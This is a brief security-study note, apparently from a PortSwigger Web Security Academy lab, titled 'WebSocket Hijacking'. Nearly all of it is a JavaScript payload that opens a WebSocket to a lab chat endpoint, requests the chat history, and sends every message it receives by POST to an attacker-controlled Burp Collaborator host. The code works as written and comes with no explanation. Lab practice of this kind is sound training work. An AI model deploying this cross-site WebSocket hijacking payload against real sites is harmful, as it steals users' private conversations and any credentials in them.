---
tags:
  - web
  - security
---
### [[WebSocket Hijacking]]
```js
var ws = new WebSocket("wss://0acb003304fe301e8023033900f900cf.web-security-academy.net/chat");

ws.onopen = () => ws.send("READY");


ws.onmessage = function (evt) {
      console.log("EVNET");
      var message = evt.data;
      fetch("https://jzmrsokuzcz3gquw83xz8wqeg5mwanyc.oastify.com", {method: 'POST', mode: 'no-cors', body: evt.data});
};

```